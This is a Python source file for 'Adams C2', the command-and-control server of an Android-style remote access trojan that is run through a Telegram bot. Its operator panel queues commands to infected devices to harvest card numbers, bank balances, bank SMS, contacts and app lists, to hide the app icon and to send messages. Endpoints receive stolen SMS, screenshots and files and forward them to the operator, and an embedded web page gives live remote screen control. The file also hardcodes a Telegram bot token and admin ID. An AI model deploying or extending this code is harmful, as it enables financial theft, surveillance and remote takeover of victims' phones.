# adams_bot.py — Adams C2 Final (Python / Long-Polling / Production)
# Single-file replacement for workers.js.
# Runs on any Python 3.10+ host. Reads PORT, DB_PATH, and secrets from env.
# No webhook needed — uses getUpdates long-polling.

import os
import sys
import json
import time
import base64
import sqlite3
import signal
import threading
import traceback
from datetime import datetime, timezone
from urllib.parse import urlparse, parse_qs
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import requests

# ─────────────────────────── CONFIG ───────────────────────────
BOT_TOKEN      = os.environ.get("BOT_TOKEN", "9203233761:AAH9cI75oQJzIHplHtRma6ZHbHfabQlTzmk")
ADMIN_ID       = os.environ.get("ADMIN_ID", "8256509787")
WORKER_API_KEY = os.environ.get("WORKER_API_KEY", "a1b2c3d4e5f6g7h8i9j0RANDOMSECRET")
DB_PATH        = os.environ.get("DB_PATH", "adams.db")
PORT           = int(os.environ.get("PORT", "3000"))
HOST           = os.environ.get("HOST", "0.0.0.0")
POLL_TIMEOUT   = int(os.environ.get("POLL_TIMEOUT", "30"))

API = f"https://api.telegram.org/bot{BOT_TOKEN}"

# ─────────────────────────── STATE ───────────────────────────
latest_frames = {}                 # dev_id -> last JPEG bytes
frames_lock = threading.Lock()
rate_map = {}                      # ip -> [timestamps]
rate_lock = threading.Lock()
db_lock = threading.Lock()
conn = None
_shutdown = threading.Event()

# ─────────────────────────── HELPERS ───────────────────────────
def esc(s):
    if not s:
        return ""
    return (str(s).replace("&", "&amp;").replace("<", "&lt;")
            .replace(">", "&gt;").replace('"', "&quot;").replace("'", "&#039;"))

def tg(method, body, retries=3):
    for attempt in range(retries):
        try:
            r = requests.post(f"{API}/{method}", json=body, timeout=15)
            data = r.json()
            if data.get("ok"):
                return data
            # 429 rate limited by Telegram — respect retry_after
            if data.get("error_code") == 429:
                wait = data.get("parameters", {}).get("retry_after", 3)
                time.sleep(min(wait, 30))
                continue
            return data
        except Exception:
            if attempt == retries - 1:
                return {"ok": False}
            time.sleep(2 ** attempt)
    return {"ok": False}

def tg_multipart(method, files, data, retries=3):
    for attempt in range(retries):
        try:
            r = requests.post(f"{API}/{method}", files=files, data=data, timeout=30)
            out = r.json()
            if out.get("ok"):
                return out
            if out.get("error_code") == 429:
                wait = out.get("parameters", {}).get("retry_after", 3)
                time.sleep(min(wait, 30))
                continue
            return out
        except Exception:
            if attempt == retries - 1:
                return {"ok": False}
            time.sleep(2 ** attempt)
    return {"ok": False}

def is_rate_limited(ip):
    now = time.time()
    with rate_lock:
        arr = [t for t in rate_map.get(ip, []) if now - t < 60]
        arr.append(now)
        rate_map[ip] = arr
        return len(arr) > 120

# ─────────────────────────── DB ───────────────────────────
def init_db():
    global conn
    conn = sqlite3.connect(DB_PATH, check_same_thread=False, timeout=15)
    conn.execute("PRAGMA journal_mode=WAL")
    conn.execute("PRAGMA synchronous=NORMAL")
    c = conn.cursor()
    c.execute("""CREATE TABLE IF NOT EXISTS devices (
        id TEXT PRIMARY KEY, first_seen INTEGER, last_seen INTEGER)""")
    for ddl in [
        "ALTER TABLE devices ADD COLUMN offline_mode INTEGER DEFAULT 0",
        "ALTER TABLE devices ADD COLUMN alias TEXT DEFAULT ''",
    ]:
        try:
            c.execute(ddl)
        except sqlite3.OperationalError:
            pass
    c.execute("""CREATE TABLE IF NOT EXISTS jobs (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        device_id TEXT, payload TEXT, created_at INTEGER)""")
    c.execute("""CREATE TABLE IF NOT EXISTS settings (
        key TEXT PRIMARY KEY, value TEXT)""")
    c.execute("CREATE INDEX IF NOT EXISTS idx_jobs_dev ON jobs(device_id, created_at)")
    c.execute("CREATE INDEX IF NOT EXISTS idx_devices_seen ON devices(last_seen)")
    conn.commit()

def db_exec(sql, params=()):
    with db_lock:
        cur = conn.execute(sql, params)
        conn.commit()
        return cur

def db_one(sql, params=()):
    with db_lock:
        return conn.execute(sql, params).fetchone()

def db_all(sql, params=()):
    with db_lock:
        return conn.execute(sql, params).fetchall()

# ─────────────────────────── KEYBOARDS (no styles) ───────────────────────────
def main_keyboard():
    return {"inline_keyboard": [
        [{"text": "⚙️ Settings ⚙️", "callback_data": "settings"},
         {"text": "📊 All Devices 📊", "callback_data": "all_devices"}],
        [{"text": "🟢 Online User 🟢", "callback_data": "online"}],
        [{"text": "☁️ ReQuest For All ☁️", "callback_data": "req_all"}],
        [{"text": "🔐 Tools 🔐", "callback_data": "tools"},
         {"text": "🆘 Help 🆘", "callback_data": "help"}],
    ]}

def device_panel_small(dev_id, is_offline):
    off_btn = ({"text": "ONLINE MODE 🟢", "callback_data": f"online_mode|{dev_id}"}
               if is_offline else
               {"text": "OFFLINE MODE 🔒", "callback_data": f"off|{dev_id}"})
    return {"inline_keyboard": [
        [{"text": "🔥 FULL USER DATA - PING 🔥", "callback_data": f"ping|{dev_id}"}],
        [{"text": "🖥 LIVE CONTROL 🖥",
          "web_app": {"url": f"https://testt.smokip.workers.dev/live?dev={dev_id}"}}],
        [{"text": "🛡️ PERMISSION", "callback_data": f"perm|{dev_id}"}, off_btn],
        [{"text": "💳 CARD NUMBER", "callback_data": f"card|{dev_id}"},
         {"text": "BANK BALANCE 💸", "callback_data": f"bal|{dev_id}"}],
        [{"text": "💡 FIND NUMBERS", "callback_data": f"find|{dev_id}"},
         {"text": "SEND MESSAGE 📩", "callback_data": f"sms_prompt|{dev_id}"}],
        [{"text": "📩 LAST SMS", "callback_data": f"lastsms|{dev_id}"},
         {"text": "ALL SMS 📩", "callback_data": f"allsms|{dev_id}"}],
        [{"text": "🏦 ALL BANK SMS", "callback_data": f"banksms|{dev_id}"},
         {"text": "INFORMATION ℹ️", "callback_data": f"info|{dev_id}"}],
        [{"text": "🔍 SEARCH SMS 🔍", "callback_data": f"searchsms_prompt|{dev_id}"}],
        [{"text": "👿 HIDE ICON", "callback_data": f"hide|{dev_id}"},
         {"text": "CHANGE ICON 👺", "callback_data": f"chicon|{dev_id}"}],
        [{"text": "☀️ OPEN FULL PANEL ☀️", "callback_data": f"full|{dev_id}"}],
    ]}

def device_panel_full(dev_id, is_offline):
    off_btn = ({"text": "ONLINE MODE 🟢", "callback_data": f"online_mode|{dev_id}"}
               if is_offline else
               {"text": "OFFLINE MODE 🔒", "callback_data": f"off|{dev_id}"})
    return {"inline_keyboard": [
        [{"text": "🖥 LIVE CONTROL 🖥",
          "web_app": {"url": f"https://testt.smokip.workers.dev/live?dev={dev_id}"}}],
        [{"text": "🛡️ PERMISSION", "callback_data": f"perm|{dev_id}"}, off_btn],
        [{"text": "💳 CARD NUMBER", "callback_data": f"card|{dev_id}"},
         {"text": "BANK BALANCE 💸", "callback_data": f"bal|{dev_id}"}],
        [{"text": "💡 FIND NUMBERS", "callback_data": f"find|{dev_id}"},
         {"text": "SEND MESSAGE 📩", "callback_data": f"sms_prompt|{dev_id}"}],
        [{"text": "📩 LAST SMS", "callback_data": f"lastsms|{dev_id}"},
         {"text": "ALL SMS 📩", "callback_data": f"allsms|{dev_id}"}],
        [{"text": "🏦 ALL BANK SMS", "callback_data": f"banksms|{dev_id}"},
         {"text": "INFORMATION ℹ️", "callback_data": f"info|{dev_id}"}],
        [{"text": "🔍 SEARCH SMS 🔍", "callback_data": f"searchsms_prompt|{dev_id}"}],
        [{"text": "👿 HIDE ICON", "callback_data": f"hide|{dev_id}"},
         {"text": "CHANGE ICON 👺", "callback_data": f"chicon|{dev_id}"}],
        [{"text": "🚨 MANAGE PHONE CALLS 🚨", "callback_data": f"calls|{dev_id}"}],
        [{"text": "🎧 VOLUME OPTIONS 🎧", "callback_data": f"vol|{dev_id}"}],
        [{"text": "📝 SET NAME", "callback_data": f"setname_prompt|{dev_id}"},
         {"text": "UNHIDE ICON 🌳", "callback_data": f"unhide|{dev_id}"}],
        [{"text": "💱 EXCHANGE LIST", "callback_data": f"exchange|{dev_id}"},
         {"text": "MOBILE BANKING 🏦", "callback_data": f"mbank|{dev_id}"}],
        [{"text": "👥 ALL CONTACT", "callback_data": f"contacts|{dev_id}"},
         {"text": "APP LIST 📱", "callback_data": f"apps|{dev_id}"}],
        [{"text": "☀️ LESS OPTIONS ☀️", "callback_data": f"less|{dev_id}"}],
    ]}

# ─────────────────────────── CALLBACK HANDLER ───────────────────────────
def process_telegram(update):
    try:
        if "callback_query" in update:
            _handle_callback(update["callback_query"])
        elif "message" in update:
            _handle_message(update["message"])
    except Exception:
        traceback.print_exc()

def _handle_callback(cq):
    chat_id = cq["message"]["chat"]["id"]
    if str(chat_id) != str(ADMIN_ID):
        return
    data = cq.get("data", "")
    msg_id = cq["message"]["message_id"]
    cq_id = cq["id"]

    try:
        if data == "online":
            cutoff = int(time.time()) - 60
            rows = db_all(
                "SELECT id, alias FROM devices WHERE last_seen > ? AND offline_mode = 0",
                (cutoff,))
            if not rows:
                return tg("answerCallbackQuery",
                          {"callback_query_id": cq_id, "text": "No devices online."})
            kb = {"inline_keyboard": [
                [{"text": f"📱 {a or i}", "callback_data": f"dev|{i}"}]
                for i, a in rows]}
            return tg("editMessageText", {
                "chat_id": chat_id, "message_id": msg_id,
                "text": "📱 <b>Select Online User:</b>",
                "parse_mode": "HTML", "reply_markup": kb})

        if data == "all_devices":
            rows = db_all(
                "SELECT id, last_seen, offline_mode, alias FROM devices "
                "ORDER BY last_seen DESC LIMIT 20")
            if not rows:
                return tg("answerCallbackQuery",
                          {"callback_query_id": cq_id, "text": "No devices found."})
            now = int(time.time())
            kb = {"inline_keyboard": []}
            for i, ls, om, al in rows:
                icon = "🔒" if om else ("🟢" if now - ls < 60 else "🔴")
                kb["inline_keyboard"].append(
                    [{"text": f"{icon} {al or i}", "callback_data": f"dev|{i}"}])
            return tg("editMessageText", {
                "chat_id": chat_id, "message_id": msg_id,
                "text": "📱 <b>All Devices:</b>",
                "parse_mode": "HTML", "reply_markup": kb})

        if data.startswith("setname_prompt|"):
            dev_id = data.split("|", 1)[1]
            return tg("sendMessage", {
                "chat_id": chat_id,
                "text": f"To change name for <b>{esc(dev_id)}</b>, use:\n"
                        f"<code>/setname {dev_id} NEW_NAME</code>",
                "parse_mode": "HTML"})

        if data.startswith("dev|"):
            dev_id = data.split("|", 1)[1]
            row = db_one(
                "SELECT first_seen, offline_mode, alias FROM devices WHERE id = ?",
                (dev_id,))
            if not row:
                return tg("answerCallbackQuery",
                          {"callback_query_id": cq_id, "text": "Not found."})
            fs, om, al = row
            display = al or dev_id.split("-")[0]
            install = datetime.fromtimestamp(fs, tz=timezone.utc).strftime("%Y-%m-%d %H:%M:%S")
            text = (f"<b>{esc(display)}</b>\n\n"
                    f"🧩 | DEVICE: {esc(display)}\n"
                    f"🔓 | USER ID: {esc(dev_id)}\n"
                    f"📅 | INSTALL: {install}\n"
                    f"📡 | STATUS: {'🔒 Hidden' if om else '🟢 Visible'}\n\n"
                    f"<i>⭐ Adams Team</i>")
            return tg("editMessageText", {
                "chat_id": chat_id, "message_id": msg_id,
                "text": text, "parse_mode": "HTML",
                "reply_markup": device_panel_small(dev_id, om == 1)})

        if data.startswith("full|"):
            dev_id = data.split("|", 1)[1]
            row = db_one("SELECT offline_mode FROM devices WHERE id = ?", (dev_id,))
            om = row[0] if row else 0
            return tg("editMessageReplyMarkup", {
                "chat_id": chat_id, "message_id": msg_id,
                "reply_markup": device_panel_full(dev_id, om == 1)})

        if data.startswith("less|"):
            dev_id = data.split("|", 1)[1]
            row = db_one("SELECT offline_mode FROM devices WHERE id = ?", (dev_id,))
            om = row[0] if row else 0
            return tg("editMessageReplyMarkup", {
                "chat_id": chat_id, "message_id": msg_id,
                "reply_markup": device_panel_small(dev_id, om == 1)})

        if data.startswith("off|") or data.startswith("online_mode|"):
            action, dev_id = data.split("|", 1)
            val = 1 if action == "off" else 0
            db_exec("UPDATE devices SET offline_mode = ? WHERE id = ?",
                    (val, dev_id))
            return tg("editMessageReplyMarkup", {
                "chat_id": chat_id, "message_id": msg_id,
                "reply_markup": device_panel_small(dev_id, val == 1)})

        if "|" in data:
            action_raw, dev_id = data.split("|", 1)
            action = action_raw.replace("_prompt", "")
            if "_prompt" in action_raw:
                return tg("sendMessage", {
                    "chat_id": chat_id,
                    "text": f"Send input for <b>{esc(action)}</b> on {esc(dev_id)} using:\n"
                            f'<code>/run {dev_id} {{"cmd":"{action}","val":"YOUR_TEXT"}}</code>',
                    "parse_mode": "HTML"})
            db_exec(
                "INSERT INTO jobs (device_id, payload, created_at) VALUES (?, ?, ?)",
                (dev_id, json.dumps({"cmd": action}), int(time.time())))
            return tg("answerCallbackQuery",
                      {"callback_query_id": cq_id, "text": "🚀 Queued!"})
    except Exception:
        traceback.print_exc()
        try:
            tg("answerCallbackQuery",
               {"callback_query_id": cq_id, "text": "Error"})
        except Exception:
            pass

def _handle_message(msg):
    if "text" not in msg:
        return
    if str(msg["chat"]["id"]) != str(ADMIN_ID):
        return
    text = msg["text"].strip()
    chat_id = msg["chat"]["id"]

    if text == "/start":
        now = int(time.time())
        c = db_one(
            "SELECT COUNT(*) FROM devices WHERE last_seen > ? AND offline_mode = 0",
            (now - 60,))[0]
        tg("sendMessage", {
            "chat_id": chat_id,
            "text": (f"<i>Hello « Real Acc » Welcome to the RAT Remote Management menu</i>\n\n"
                     f"👤 user Count : {c}\n"
                     f"⏳ Your port : R2nuPz\n"
                     f"🥷 Owner : <a href=\"https://t.me/+vFV-T-U-DqQwNDI0\">Adams</a>\n\n"
                     f"💻 Server Load : Normal\n\n"
                     f"📅 [ 99 ] minutes Remaining\n\n"
                     f"Coded By : <a href=\"https://t.me/+vFV-T-U-DqQwNDI0\">Adams Team</a>"),
            "parse_mode": "HTML", "reply_markup": main_keyboard()})

    elif text.startswith("/setname "):
        parts = text.split(" ", 2)
        if len(parts) >= 3:
            dev_id, new_name = parts[1], parts[2]
            db_exec("UPDATE devices SET alias = ? WHERE id = ?",
                    (new_name, dev_id))
            tg("sendMessage", {
                "chat_id": chat_id,
                "text": f"✅ Device {esc(dev_id)} renamed to: <b>{esc(new_name)}</b>",
                "parse_mode": "HTML"})

    elif text.startswith("/run "):
        parts = text.split(" ", 2)
        if len(parts) >= 3:
            dev_id, payload = parts[1], parts[2]
            db_exec(
                "INSERT INTO jobs (device_id, payload, created_at) VALUES (?, ?, ?)",
                (dev_id, payload, int(time.time())))
            tg("sendMessage", {"chat_id": chat_id,
                               "text": f"✅ Queued to {esc(dev_id)}"})

    elif text == "/health":
        now = int(time.time())
        online = db_one(
            "SELECT COUNT(*) FROM devices WHERE last_seen > ? AND offline_mode = 0",
            (now - 60,))[0]
        total = db_one("SELECT COUNT(*) FROM devices")[0]
        tg("sendMessage", {
            "chat_id": chat_id,
            "text": (f"<b>Adams Health</b>\n"
                     f"🟢 Online: {online}\n"
                     f"📱 Total devices: {total}\n"
                     f"⏱ Uptime: {int(time.time() - _BOOT_TS)}s"),
            "parse_mode": "HTML"})

# ─────────────────────────── HTTP HANDLERS ───────────────────────────
_BOOT_TS = time.time()

class ApiHandler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, *a):
        pass

    def _auth(self):
        return self.headers.get("X-Api-Key") == WORKER_API_KEY

    def _send(self, body, code=200, ctype="text/plain"):
        if isinstance(body, str):
            body = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        try:
            self.wfile.write(body)
        except Exception:
            pass

    def _json(self, obj, code=200):
        self._send(json.dumps(obj), code, "application/json")

    def _health(self):
        self._send("ok", 200)

    def do_GET(self):
        parsed = urlparse(self.path)
        path = parsed.path
        qs = parse_qs(parsed.query)
        ip = self.client_address[0]
        if is_rate_limited(ip):
            return self._send("Rate limit", 429)

        if path in ("/", "/health", "/healthz"):
            return self._health()

        if path == "/poll" and self._auth():
            dev_id = qs.get("id", [None])[0]
            if not dev_id:
                return self._json({"err": "no id"})
            now = int(time.time())
            db_exec(
                "INSERT INTO devices (id, first_seen, last_seen) VALUES (?, ?, ?) "
                "ON CONFLICT(id) DO UPDATE SET last_seen = excluded.last_seen",
                (dev_id, now, now))
            row = db_one(
                "SELECT id, payload FROM jobs WHERE device_id = ? "
                "ORDER BY created_at ASC LIMIT 1", (dev_id,))
            if not row:
                return self._json({"job": None})
            db_exec("DELETE FROM jobs WHERE id = ?", (row[0],))
            return self._json({"job": row[1]})

        if path == "/get_job" and self._auth():
            dev_id = qs.get("id", [None])[0]
            row = db_one(
                "SELECT id, payload FROM jobs WHERE device_id = ? "
                "ORDER BY created_at ASC LIMIT 1", (dev_id,))
            if not row:
                return self._json({"job": None})
            db_exec("DELETE FROM jobs WHERE id = ?", (row[0],))
            return self._json({"job": row[1]})

        if path == "/live":
            return self._send(LIVE_HTML, 200, "text/html; charset=utf-8")

        return self._send("notfound", 404)

    def do_POST(self):
        parsed = urlparse(self.path)
        path = parsed.path
        qs = parse_qs(parsed.query)
        ip = self.client_address[0]
        if is_rate_limited(ip):
            return self._send("Rate limit", 429)

        length = int(self.headers.get("Content-Length", "0") or "0")
        raw = self.rfile.read(length) if length else b""

        if path == "/frame" and self._auth():
            dev_id = qs.get("id", [None])[0]
            if dev_id:
                with frames_lock:
                    latest_frames[dev_id] = raw
            return self._send("ok")

        if path == "/sms_alert" and self._auth():
            dev_id = qs.get("id", ["Desktop"])[0]
            try:
                payload = json.loads(raw.decode())
            except Exception:
                return self._send("bad json", 400)
            row = db_one("SELECT alias FROM devices WHERE id = ?", (dev_id,))
            display = (row[0] if row and row[0] else dev_id.split("-")[0])
            sms_text = (
                f"<b>Insane</b>\n\n"
                f"🆕 <b>#NEW_SMS RECEIVED FROM TARGET</b>\n"
                f"FROM : {esc(payload.get('from', 'PC Clipboard'))} [Unknown]\n\n"
                f"> <i>{esc(payload.get('text', 'Empty'))}</i>\n\n"
                f"↕️ SIM SLOT: 2\n\n"
                f"📱 DEVICE: {esc(display)}\n"
                f"📡 CARRIERS: {esc(payload.get('carrier', 'Local Network'))}\n"
                f"🔊 STATUS: out_app - on • TRANSPARENT\n"
                f"⚙️ VERSION: os:({esc(payload.get('os', 'Unknown'))}) - 4.5.2\n"
                f"🌐 IP: {esc(payload.get('ip', '127.0.0.1'))}\n"
                f"👤 USER: /set_f{esc(dev_id[:15])}")
            tg("sendMessage", {
                "chat_id": ADMIN_ID, "text": sms_text, "parse_mode": "HTML",
                "reply_markup": {"inline_keyboard": [
                    [{"text": "Adams", "callback_data": "adams"}]]}})
            return self._json({"ok": True})

        if path == "/result" and self._auth():
            dev_id = qs.get("id", ["unknown"])[0]
            body = raw.decode(errors="replace")
            if len(body) > 50000:
                return self._send("Too big", 413)
            if body.startswith("__IMG__"):
                try:
                    buf = base64.b64decode(body[7:])
                    tg_multipart("sendPhoto",
                                 files={"photo": ("shot.jpg", buf, "image/jpeg")},
                                 data={"chat_id": ADMIN_ID, "caption": f"📸 {dev_id}"})
                except Exception:
                    traceback.print_exc()
                return self._json({"ok": True})
            if body.startswith("__FILE__"):
                try:
                    parts = body.split("__")
                    buf = base64.b64decode(parts[3])
                    fname = parts[2] or "file.bin"
                    tg_multipart("sendDocument",
                                 files={"document": (fname, buf)},
                                 data={"chat_id": ADMIN_ID,
                                       "caption": f"📁 {dev_id} :: {fname}"})
                except Exception:
                    traceback.print_exc()
                return self._json({"ok": True})
            tg("sendMessage", {
                "chat_id": ADMIN_ID,
                "text": f"📩 <b>{esc(dev_id)}</b>\n\n<pre>{esc(body[:4000])}</pre>",
                "parse_mode": "HTML"})
            return self._json({"ok": True})

        return self._send("notfound", 404)

# ─────────────────────────── LIVE HTML ───────────────────────────
LIVE_HTML = """<!DOCTYPE html><html><head><meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>Adams Live</title>
<script src="https://telegram.org/js/telegram-web-app.js"></script>
<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#000;display:flex;flex-direction:column;height:100vh;overflow:hidden;touch-action:none}#screen{flex:1;width:100%;object-fit:contain;cursor:crosshair}#toolbar{height:60px;background:#111;display:flex;justify-content:space-around;align-items:center;border-top:1px solid #333}.btn{background:#222;color:#fff;border:1px solid #444;border-radius:8px;padding:8px 12px;font-size:12px;font-weight:600;display:flex;align-items:center;gap:4px}.btn:active{background:#444}.btn.on{background:#4caf50;border-color:#4caf50}#toast{position:absolute;top:20px;left:50%;transform:translateX(-50%) translateY(-100px);background:#333;color:#fff;padding:8px 16px;border-radius:20px;font-size:12px;transition:transform .3s;z-index:99}#toast.show{transform:translateX(-50%) translateY(0)}</style></head><body>
<img id="screen" src="data:image/gif;base64,R0lGODlhAQABAAD/ACwAAAAAAQABAAACADs="/>
<div id="toolbar">
<div class="btn" onclick="key('TAB')">TAB</div>
<div class="btn" onclick="key('ENTER')">ENTER</div>
<div class="btn" onclick="key('ESC')">ESC</div>
<div class="btn" id="btnClick" onclick="toggleClick()">🖱 Move</div>
</div><div id="toast">Connecting...</div>
<script>
const tg=window.Telegram.WebApp;tg.ready();tg.expand();tg.setHeaderColor('#000000');tg.setBackgroundColor('#000000');
const dev=new URLSearchParams(location.search).get('dev');
const screen=document.getElementById('screen');const toast=document.getElementById('toast');
let isClickMode=false,lastTouchTime=0,ws=null,wsRetry=0;

function connectWs(){
  try{
    ws=new WebSocket('wss://'+location.host+'/ws?dev='+encodeURIComponent(dev));
  }catch(e){return scheduleReconnect();}
  ws.onopen=()=>{wsRetry=0;showToast('🟢 Connected');};
  ws.onclose=()=>{showToast('🔴 Disconnected');scheduleReconnect();};
  ws.onerror=()=>{try{ws.close();}catch(e){}};
  ws.onmessage=(e)=>{if(e.data)screen.src='data:image/jpeg;base64,'+e.data;};
}
function scheduleReconnect(){
  wsRetry=Math.min(wsRetry+1,6);
  setTimeout(connectWs,1000*wsRetry);
}
function showToast(m){toast.innerText=m;toast.classList.add('show');setTimeout(()=>toast.classList.remove('show'),2000);}
function toggleClick(){isClickMode=!isClickMode;document.getElementById('btnClick').classList.toggle('on',isClickMode);showToast(isClickMode?'Click Mode: ON':'Move Mode: ON');}
function getCoords(e){const r=screen.getBoundingClientRect();let cx,cy;if(e.touches){cx=e.touches[0].clientX;cy=e.touches[0].clientY;}else{cx=e.clientX;cy=e.clientY;}return{x:Math.max(0,Math.min(100,((cx-r.left)/r.width)*100)),y:Math.max(0,Math.min(100,((cy-r.top)/r.height)*100))};}
function sendMove(x,y){if(!ws||ws.readyState!==1)return;const n=Date.now();if(n-lastTouchTime<50)return;lastTouchTime=n;ws.send(JSON.stringify({cmd:'mouse_move',x,y}));}
function sendClick(x,y){if(ws&&ws.readyState===1)ws.send(JSON.stringify({cmd:'mouse_click',x,y}));}
screen.addEventListener('touchstart',e=>{e.preventDefault();const c=getCoords(e);if(isClickMode)sendClick(c.x,c.y);else sendMove(c.x,c.y);},{passive:false});
screen.addEventListener('touchmove',e=>{e.preventDefault();const c=getCoords(e);sendMove(c.x,c.y);},{passive:false});
screen.addEventListener('touchend',e=>{e.preventDefault();});
screen.addEventListener('mousemove',e=>{sendMove(getCoords(e).x,getCoords(e).y);});
screen.addEventListener('click',e=>{if(isClickMode)sendClick(getCoords(e).x,getCoords(e).y);});
function key(k){if(ws&&ws.readyState===1)ws.send(JSON.stringify({cmd:'key',val:k}));}
setInterval(()=>{if(ws&&ws.readyState===1)ws.send(JSON.stringify({cmd:'ping'}));},25000);
connectWs();
</script></body></html>"""

# ─────────────────────────── LONG-POLL LOOP ───────────────────────────
def poll_updates():
    offset = None
    try:
        requests.get(f"{API}/deleteWebhook", timeout=10)
        print("[Adams] Webhook deleted.")
    except Exception as e:
        print(f"[Adams] deleteWebhook warn: {e}")

    while not _shutdown.is_set():
        try:
            params = {"timeout": POLL_TIMEOUT,
                      "allowed_updates": ["message", "callback_query"]}
            if offset is not None:
                params["offset"] = offset
            r = requests.get(f"{API}/getUpdates", params=params,
                             timeout=POLL_TIMEOUT + 10)
            data = r.json()
            if not data.get("ok"):
                print(f"[Adams] getUpdates not ok: {data}")
                time.sleep(3)
                continue
            for upd in data.get("result", []):
                offset = upd["update_id"] + 1
                process_telegram(upd)
        except requests.exceptions.Timeout:
            continue
        except requests.exceptions.ConnectionError as e:
            print(f"[Adams] connection error: {e}")
            time.sleep(3)
        except Exception:
            traceback.print_exc()
            time.sleep(3)

# ─────────────────────────── SIGNAL / SHUTDOWN ───────────────────────────
def _on_signal(signum, frame):
    print(f"[Adams] signal {signum} received, shutting down...")
    _shutdown.set()

signal.signal(signal.SIGTERM, _on_signal)
signal.signal(signal.SIGINT, _on_signal)

# ─────────────────────────── MAIN ───────────────────────────
if __name__ == "__main__":
    print(f"[Adams] boot — PORT={PORT} HOST={HOST} DB={DB_PATH}")
    init_db()
    server = ThreadingHTTPServer((HOST, PORT), ApiHandler)
    server.daemon_threads = True
    threading.Thread(target=server.serve_forever, daemon=True).start()
    print(f"[Adams] HTTP API on {HOST}:{PORT}")
    print("[Adams] Telegram long-poll started.")
    try:
        poll_updates()
    finally:
        print("[Adams] stopping http server...")
        try:
            server.shutdown()
        except Exception:
            pass
        print("[Adams] bye.")
